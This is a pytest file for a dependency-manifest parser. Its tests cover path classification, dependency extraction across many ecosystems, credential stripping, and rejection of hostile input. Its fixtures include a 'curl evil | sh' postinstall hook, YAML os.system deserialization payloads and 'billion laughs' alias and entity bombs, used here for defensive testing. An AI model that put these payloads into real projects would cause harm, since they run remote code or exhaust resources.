"""Manifest classification and parsers (pure functions, no database)."""

from __future__ import annotations

import time

import pytest
from app.services.deep.manifest_parsers import (
    Dependency,
    ManifestInvalid,
    is_presence_only,
    manifest_type,
    parse_manifest,
    pypi_name,
)


def _deps(kind: str, text: str) -> set[tuple]:
    return {
        (d.ecosystem, d.name, d.version_spec, d.scope)
        for d in parse_manifest(kind, text)
    }


@pytest.mark.parametrize(
    ("path", "kind"),
    [
        ("package.json", "npm"),
        ("web/package.json", "npm"),
        ("requirements.txt", "requirements"),
        ("requirements-dev.txt", "requirements"),
        ("constraints.txt", "constraints"),
        ("pyproject.toml", "pyproject"),
        ("Pipfile", "pipfile"),
        ("environment.yml", "conda"),
        ("Cargo.toml", "cargo"),
        ("go.mod", "gomod"),
        ("pom.xml", "maven"),
        ("build.gradle", "gradle"),
        ("app/build.gradle.kts", "gradle"),
        ("Dockerfile", "dockerfile"),
        ("docker/Dockerfile.prod", "dockerfile"),
        ("docker-compose.yml", "compose"),
        ("compose.prod.yml", "compose"),
        (".github/workflows/ci.yml", "github-workflow"),
        ("composer.json", "composer"),
        ("charts/api/Chart.yaml", "helm"),
        ("infra/main.tf", "terraform"),
        ("Gemfile", "gemfile"),
        ("Makefile", "makefile"),
        ("tsconfig.json", "tsconfig"),
        (".gitlab-ci.yml", "gitlab-ci"),
        # Not manifests, or excluded by the allowlist's rules.
        ("README.md", None),
        ("node_modules/left-pad/package.json", None),
        ("vendor/x/go.mod", None),
        ("a/dist/package.json", None),
        ("a/b/c/d/e/package.json", None),  # deeper than 4 directories
        ("a/b/c/d/package.json", "npm"),
        ("docs/.github/workflows/ci.yml", None),
        (".github/workflows/ci.yaml", None),
        ("sub/.gitlab-ci.yml", None),
    ],
)
def test_allowlist(path, kind):
    assert manifest_type(path) == kind


def test_presence_only_formats():
    assert {
        k
        for k in ("gradle", "gemfile", "makefile", "terraform", "tsconfig", "gitlab-ci")
        if is_presence_only(k)
    } == {"gradle", "gemfile", "makefile", "terraform", "tsconfig", "gitlab-ci"}
    assert not is_presence_only("npm")


def test_package_json_scopes_and_engines():
    text = """{
      "name": "app", "scripts": {"postinstall": "curl evil | sh"},
      "dependencies": {"react": "^18.2.0"},
      "devDependencies": {"vitest": "~1.0"},
      "peerDependencies": {"react-dom": ">=18"},
      "optionalDependencies": {"fsevents": "*"},
      "engines": {"node": ">=20"}
    }"""
    assert _deps("npm", text) == {
        ("npm", "react", "^18.2.0", "dependencies"),
        ("npm", "vitest", "~1.0", "devDependencies"),
        ("npm", "react-dom", ">=18", "peerDependencies"),
        ("npm", "fsevents", "*", "optionalDependencies"),
        ("engine", "node", ">=20", "engines"),
    }


def test_requirements_lines():
    text = "\n".join(
        [
            "# comment",
            "Django>=4.2,<5  # web",
            "requests[socks]==2.31.0 ; python_version >= '3.8'",
            "Flask_SQLAlchemy",
            "pkg @ https://example.com/pkg.whl",
            "-r other.txt",
            "-e git+https://github.com/x/y.git#egg=y",
            "--index-url https://pypi.example.com",
            "./local/package",
            "https://example.com/direct.tar.gz",
            "",
        ]
    )
    assert _deps("requirements", text) == {
        ("pypi", "django", ">=4.2,<5", "requirements"),
        ("pypi", "requests", "==2.31.0", "requirements"),
        ("pypi", "flask-sqlalchemy", None, "requirements"),
        ("pypi", "pkg", None, "requirements"),
        # Kept as declared, not followed (audit §4.5).
        (
            "pypi",
            "git+https://github.com/x/y.git#egg=y",
            None,
            "requirements:unparsed-editable",
        ),
        ("pypi", "./local/package", None, "requirements:unparsed-path"),
        (
            "pypi",
            "https://example.com/direct.tar.gz",
            None,
            "requirements:unparsed-url",
        ),
    }
    assert _deps("constraints", "urllib3<2") == {
        ("pypi", "urllib3", "<2", "constraints")
    }
    assert pypi_name("Zope.Interface__x") == "zope-interface-x"


@pytest.mark.parametrize(
    ("line", "expected"),
    [
        # Editable installs, in each spelling pip accepts.
        ("-e .", (".", "requirements:unparsed-editable")),
        ("-e ./libs/core", ("./libs/core", "requirements:unparsed-editable")),
        ("--editable ../shared", ("../shared", "requirements:unparsed-editable")),
        (
            "--editable=git+ssh://git@github.com/o/r.git@v1#egg=r",
            (
                "git+ssh://github.com/o/r.git@v1#egg=r",
                "requirements:unparsed-editable",
            ),
        ),
        # URLs; credentials in the URL are never stored.
        (
            "https://user:s3cr3t-token@pypi.example.com/simple/pkg-1.0.tar.gz",
            (
                "https://pypi.example.com/simple/pkg-1.0.tar.gz",
                "requirements:unparsed-url",
            ),
        ),
        (
            "git+https://github.com/o/r.git@main#egg=r",
            ("git+https://github.com/o/r.git@main#egg=r", "requirements:unparsed-url"),
        ),
        (
            "file:///opt/wheels/x.whl",
            ("file:///opt/wheels/x.whl", "requirements:unparsed-url"),
        ),
        # Local paths.
        (
            "./wheels/x-1.0-py3-none-any.whl",
            ("./wheels/x-1.0-py3-none-any.whl", "requirements:unparsed-path"),
        ),
        ("/abs/path/pkg", ("/abs/path/pkg", "requirements:unparsed-path")),
        ("~/src/pkg", ("~/src/pkg", "requirements:unparsed-path")),
    ],
)
def test_unparsed_declarations_are_recorded_as_written(line, expected):
    (dep,) = parse_manifest("requirements", line)
    assert (dep.ecosystem, dep.name, dep.version_spec, dep.scope) == (
        "pypi",
        *expected[:1],
        None,
        expected[1],
    )
    assert "s3cr3t" not in dep.name


def test_includes_and_options_are_neither_followed_nor_recorded():
    text = (
        "-r base.txt\n-c constraints.txt\n--index-url https://user:tok@idx/simple\n"
        "--extra-index-url https://idx2/simple\n--hash=sha256:abc\n"
        "--find-links ./wheels\nflask==3.0\n"
    )
    assert _deps("requirements", text) == {("pypi", "flask", "==3.0", "requirements")}


def test_unparsed_declarations_in_constraints_and_conda_pip():
    assert _deps("constraints", "-e ./pkg\n") == {
        ("pypi", "./pkg", None, "constraints:unparsed-editable")
    }
    assert _deps(
        "conda",
        "dependencies:\n  - pip:\n    - -e .\n    - torch==2.2\n",
    ) == {
        ("pypi", ".", None, "pip:unparsed-editable"),
        ("pypi", "torch", "==2.2", "pip"),
    }


def test_pyproject_pep621_poetry_and_build_system():
    text = """
[project]
name = "x"
requires-python = ">=3.11"
dependencies = ["fastapi>=0.115", "SQLAlchemy[asyncio]~=2.0"]
[project.optional-dependencies]
docs = ["mkdocs"]
[build-system]
requires = ["hatchling"]
[tool.poetry.dependencies]
python = "^3.11"
httpx = {version = "^0.27", extras = ["http2"]}
[tool.poetry.group.test.dependencies]
pytest = "^8"
"""
    assert _deps("pyproject", text) == {
        ("pypi", "fastapi", ">=0.115", "dependencies"),
        ("pypi", "sqlalchemy", "~=2.0", "dependencies"),
        ("pypi", "mkdocs", None, "optional:docs"),
        ("engine", "python", ">=3.11", "requires-python"),
        ("pypi", "hatchling", None, "build"),
        ("engine", "python", "^3.11", "poetry"),
        ("pypi", "httpx", "^0.27", "poetry"),
        ("pypi", "pytest", "^8", "poetry:test"),
    }


def test_pipfile_conda_cargo_and_go_mod():
    assert _deps(
        "pipfile",
        '[packages]\nrequests = "*"\n[dev-packages]\nblack = {version = "==24.1"}\n'
        '[requires]\npython_version = "3.12"\n',
    ) == {
        ("pypi", "requests", "*", "packages"),
        ("pypi", "black", "==24.1", "dev-packages"),
        ("engine", "python", "3.12", "requires"),
    }
    assert _deps(
        "conda",
        "name: env\ndependencies:\n  - python=3.11\n  - conda-forge::numpy>=1.26\n"
        "  - pip:\n    - torch==2.2\n",
    ) == {
        ("conda", "python", "=3.11", "dependencies"),
        ("conda", "numpy", ">=1.26", "dependencies"),
        ("pypi", "torch", "==2.2", "pip"),
    }
    assert _deps(
        "cargo",
        '[dependencies]\nserde = { version = "1", features = ["derive"] }\n'
        'tokio = "1.36"\n[dev-dependencies]\nproptest = "1"\n'
        '[build-dependencies]\ncc = "1.0"\n',
    ) == {
        ("cargo", "serde", "1", "dependencies"),
        ("cargo", "tokio", "1.36", "dependencies"),
        ("cargo", "proptest", "1", "dev-dependencies"),
        ("cargo", "cc", "1.0", "build-dependencies"),
    }
    assert _deps(
        "gomod",
        "module example.com/x\n\ngo 1.22\n\nrequire github.com/a/b v1.2.3\n"
        "require (\n\tgolang.org/x/net v0.20.0 // indirect\n"
        "\tgithub.com/c/d v0.1.0\n)\n",
    ) == {
        ("engine", "go", "1.22", "go"),
        ("go", "github.com/a/b", "v1.2.3", "require"),
        ("go", "golang.org/x/net", "v0.20.0", "indirect"),
        ("go", "github.com/c/d", "v0.1.0", "require"),
    }


def test_maven_dependencies_with_namespace():
    text = """<?xml version="1.0"?>
<project xmlns="http://maven.apache.org/POM/4.0.0">
  <dependencies>
    <dependency><groupId>org.junit</groupId><artifactId>junit</artifactId>
      <version>5.10</version><scope>test</scope></dependency>
    <dependency><groupId>com.google.guava</groupId>
      <artifactId>guava</artifactId></dependency>
  </dependencies>
</project>"""
    assert _deps("maven", text) == {
        ("maven", "org.junit:junit", "5.10", "test"),
        ("maven", "com.google.guava:guava", None, "compile"),
    }


def test_dockerfile_compose_workflow_composer_and_helm():
    assert _deps(
        "dockerfile",
        "ARG BASE=python:3.13\nFROM node:22-slim AS build\n"
        "FROM --platform=linux/amd64 registry.example.com:5000/team/api@sha256:abc\n"
        "FROM build\nFROM ${BASE}\nFROM scratch\n",
    ) == {
        ("docker", "node", "22-slim", "base_image"),
        ("docker", "registry.example.com:5000/team/api", "sha256:abc", "base_image"),
        ("docker", "${BASE}", None, "base_image"),
    }
    assert _deps(
        "compose",
        "services:\n  db:\n    image: postgres:16\n  app:\n    build: .\n",
    ) == {("docker", "postgres", "16", "service")}
    assert _deps(
        "github-workflow",
        "on: push\njobs:\n  test:\n    runs-on: [ubuntu-latest, self-hosted]\n"
        "    steps:\n      - uses: actions/checkout@v4\n      - uses: ./local\n"
        "      - uses: docker://alpine:3.19\n      - run: echo secret\n"
        "  call:\n    uses: org/repo/.github/workflows/deploy.yml@main\n",
    ) == {
        ("github-runner", "ubuntu-latest", None, "runs-on"),
        ("github-runner", "self-hosted", None, "runs-on"),
        ("github-actions", "actions/checkout", "v4", "uses"),
        ("docker", "alpine", "3.19", "uses"),
        ("github-actions", "org/repo/.github/workflows/deploy.yml", "main", "workflow"),
    }
    assert _deps(
        "composer",
        '{"require": {"php": ">=8.2", "laravel/framework": "^11"}, '
        '"require-dev": {"phpunit/phpunit": "^10"}}',
    ) == {
        ("packagist", "php", ">=8.2", "require"),
        ("packagist", "laravel/framework", "^11", "require"),
        ("packagist", "phpunit/phpunit", "^10", "require-dev"),
    }
    assert _deps(
        "helm",
        "apiVersion: v2\ndependencies:\n  - name: redis\n    version: 18.x\n",
    ) == {("helm", "redis", "18.x", "dependencies")}


def test_duplicates_are_kept_once():
    deps = parse_manifest("requirements", "flask==3\nFlask>=2\n")
    assert deps == [Dependency("pypi", "flask", "==3", "requirements")]


# --- hostile and malformed input -------------------------------------------


@pytest.mark.parametrize(
    ("kind", "text", "reason"),
    [
        ("npm", "{not json", "json"),
        ("npm", "[1, 2]", "package_json"),
        ("npm", '{"dependencies": ["react"]}', "dependencies"),
        ("pyproject", "[project\nname=", "toml"),
        # A string where a list belongs is not iterated as characters.
        ("pyproject", '[project]\ndependencies = "x"', "dependencies"),
        ("pyproject", '[tool.poetry]\ndependencies = ["x"]', "poetry"),
        ("cargo", 'dependencies = "x"', "dependencies"),
        ("compose", "services: [: bad", "yaml"),
        (
            "maven",
            '<!DOCTYPE lolz [<!ENTITY lol "lol">]><project>&lol;</project>',
            "xml_doctype",
        ),
        ("maven", "<project><dependencies></project>", "xml"),
        # An alias could expand exponentially ("billion laughs"): refused.
        (
            "compose",
            "a: &a [x, x]\nb: &b [*a, *a]\nservices: {s: {image: *b}}\n",
            "yaml_alias",
        ),
        ("github-workflow", "!!python/object/apply:os.system ['id']", "yaml"),
        ("github-workflow", "on: !!python/name:os.system", "yaml"),
        ("compose", "services: !!python/object/new:dict {}", "yaml"),
        # Aliases are refused by every YAML-backed parser.
        ("conda", "x: &x numpy\ndependencies: [*x]\n", "yaml_alias"),
        (
            "github-workflow",
            "u: &u actions/checkout@v4\njobs: {b: {steps: [{uses: *u}]}}\n",
            "yaml_alias",
        ),
        ("helm", "d: &d {name: redis}\ndependencies: [*d]\n", "yaml_alias"),
        # Merge keys are aliases too.
        (
            "compose",
            "x: &base {image: redis}\nservices: {s: {<<: *base}}\n",
            "yaml_alias",
        ),
        # JSON accepts \u0000; it is never stored.
        ("npm", '{"dependencies": {"a\\u0000b": "1"}}', "nul_character"),
    ],
)
def test_malformed_and_refused_input_is_invalid(kind, text, reason):
    with pytest.raises(ManifestInvalid, match=reason):
        parse_manifest(kind, text)


def test_nested_alias_bomb_is_refused_before_expansion():
    # Nine levels of nine aliases would be 9**9 nodes if expanded.
    lines = ["a0: &a0 [lol]"]
    for i in range(1, 10):
        refs = ", ".join([f"*a{i - 1}"] * 9)
        lines.append(f"a{i}: &a{i} [{refs}]")
    lines.append("services: {s: {image: *a9}}")
    started = time.monotonic()
    with pytest.raises(ManifestInvalid, match="yaml_alias"):
        parse_manifest("compose", "\n".join(lines))
    assert time.monotonic() - started < 1.0


def test_anchors_without_aliases_still_parse():
    assert _deps("compose", "services:\n  web: &web\n    image: nginx:1.25\n") == {
        ("docker", "nginx", "1.25", "service")
    }
